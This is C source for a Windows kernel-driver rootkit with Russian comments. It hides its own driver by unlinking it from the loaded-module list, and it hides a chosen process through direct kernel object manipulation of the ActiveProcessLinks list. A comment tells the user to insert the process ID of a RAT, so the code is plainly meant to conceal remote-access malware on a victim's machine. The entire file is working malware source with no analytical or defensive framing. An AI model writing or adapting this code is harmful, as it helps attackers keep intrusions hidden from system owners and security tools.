#include <ntifs.h>
#include <ntddk.h>

#define ACTIVE_PROCESS_LINKS_OFFSET 0x448 

ULONG g_HidePid = 0;

VOID UnloadDriver(PDRIVER_OBJECT DriverObject) {
    UNREFERENCED_PARAMETER(DriverObject);
    DbgPrint("[Rootkit] Unloaded.\n");
}

// Скрытие драйвера из списка модулей
VOID HideDriver(PDRIVER_OBJECT pDriverObject) {
    PLIST_ENTRY moduleList = (PLIST_ENTRY)pDriverObject->DriverSection;
    PLIST_ENTRY prev = moduleList->Blink;
    PLIST_ENTRY next = moduleList->Flink;
    next->Blink = prev;
    prev->Flink = next;
    pDriverObject->DriverSection = NULL;
    DbgPrint("[Rootkit] Driver hidden.\n");
}

// Скрытие процесса
NTSTATUS HideProcess() {
    PEPROCESS current_proc = PsGetCurrentProcess();
    PLIST_ENTRY list_entry = (PLIST_ENTRY)((ULONG_PTR)current_proc + ACTIVE_PROCESS_LINKS_OFFSET);
    PLIST_ENTRY next_entry = list_entry->Flink;

    while (next_entry != list_entry) {
        PEPROCESS target_proc = (PEPROCESS)((ULONG_PTR)next_entry - ACTIVE_PROCESS_LINKS_OFFSET);
        ULONG current_pid = (ULONG)(ULONG_PTR)PsGetProcessId(target_proc);

        if (current_pid == g_HidePid) {
            PLIST_ENTRY blink = next_entry->Blink;
            PLIST_ENTRY flink = next_entry->Flink;
            blink->Flink = flink;
            flink->Blink = blink;
            DbgPrint("[Rootkit] Process hidden.\n");
            return STATUS_SUCCESS;
        }
        next_entry = next_entry->Flink;
    }
    return STATUS_NOT_FOUND;
}

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {
    UNREFERENCED_PARAMETER(RegistryPath);
    DriverObject->DriverUnload = UnloadDriver;
    HideDriver(DriverObject);
    g_HidePid = 4321; // Замени на PID RAT
    HideProcess();
    return STATUS_SUCCESS;
}